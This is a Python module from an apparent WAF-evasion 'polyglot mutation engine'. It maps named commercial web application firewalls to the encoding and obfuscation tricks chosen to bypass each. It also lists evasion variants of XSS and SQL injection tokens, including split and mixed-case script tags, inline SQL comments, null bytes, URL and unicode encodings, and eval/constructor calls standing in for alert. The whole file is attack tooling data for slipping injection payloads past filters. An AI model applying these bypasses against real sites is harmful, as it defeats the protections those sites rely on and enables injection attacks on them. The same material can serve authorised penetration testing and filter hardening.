"""
Polyglot Mutation Engine - WAF Bypass Rules

WAF-specific bypass rules and filter patterns.

Author: V-8 Security Research Team
"""

from typing import Dict, List


# =========================================================================
# WAF BYPASS RULES
# =========================================================================

WAF_BYPASS_RULES: Dict[str, Dict[str, List[str]]] = {
    "cloudflare": {
        "encodings": ["unicode_escape", "double_encode", "html_entity_mix"],
        "obfuscations": ["case_swap", "comment_inject_sql", "keyword_split"],
        "characteristics": ["Blocks common patterns", "ML-based detection"],
    },
    "akamai": {
        "encodings": ["triple_encode", "html_entity_mix"],
        "obfuscations": ["null_byte", "tab_inject"],
        "characteristics": ["Strong regex", "Blocks encoded attacks"],
    },
    "imperva": {
        "encodings": ["double_encode", "unicode_escape"],
        "obfuscations": ["comment_inject_sql", "case_swap"],
        "characteristics": ["Signature-based", "Whitelist approach"],
    },
    "aws_waf": {
        "encodings": ["double_encode"],
        "obfuscations": ["case_swap", "whitespace_vary"],
        "characteristics": ["Rule-based", "Managed rules"],
    },
    "modsecurity": {
        "encodings": ["unicode_escape", "double_encode"],
        "obfuscations": ["comment_inject_sql", "null_byte"],
        "characteristics": ["CRS rules", "Paranoia levels"],
    },
    "sucuri": {
        "encodings": ["html_entity_mix"],
        "obfuscations": ["case_swap"],
        "characteristics": ["Cloud-based", "Blacklist patterns"],
    },
    "f5_big_ip": {
        "encodings": ["triple_encode", "unicode_escape"],
        "obfuscations": ["comment_inject_sql", "keyword_split"],
        "characteristics": ["Enterprise-grade", "ASM signatures"],
    },
    "unknown": {
        "encodings": ["double_encode", "unicode_escape"],
        "obfuscations": ["case_swap", "comment_inject_sql"],
        "characteristics": ["Default fallback"],
    },
}


# =========================================================================
# FILTER BYPASS PATTERNS
# =========================================================================

FILTER_BYPASS_PATTERNS: Dict[str, List[str]] = {
    "<script>": [
        "<scr<script>ipt>", "<ScRiPt>", "%3Cscript%3E",
        "\\u003cscript\\u003e", "<script/x>", "<script\t>", "<script\n>",
    ],
    "</script>": [
        "</scr</script>ipt>", "</ScRiPt>", "%3C/script%3E", "\\u003c/script\\u003e",
    ],
    "SELECT": [
        "SeLeCt", "/*!SELECT*/", "S/**/ELECT", "%53%45%4C%45%43%54",
        "SELE\x00CT", "SE%00LECT", "/*!50000SELECT*/",
    ],
    "UNION": [
        "UNI/**/ON", "/*!UNION*/", "UN%00ION", "%55%4E%49%4F%4E",
        "UnIoN", "/*!50000UNION*/",
    ],
    "FROM": ["FR/**/OM", "/*!FROM*/", "FrOm", "%46%52%4F%4D"],
    "WHERE": ["WH/**/ERE", "/*!WHERE*/", "WhErE"],
    "AND": ["AN/**/D", "&&", "%26%26", "aNd"],
    "OR": ["O/**/R", "||", "%7C%7C", "oR"],
    "alert": [
        "al\\u0065rt", "prompt", "confirm",
        "[].constructor.constructor('alert(1)')()", "eval('ale'+'rt(1)')",
    ],
    "onerror": ["on\\u0065rror", "oNeRrOr", "ONERROR"],
}


__all__ = ['WAF_BYPASS_RULES', 'FILTER_BYPASS_PATTERNS']
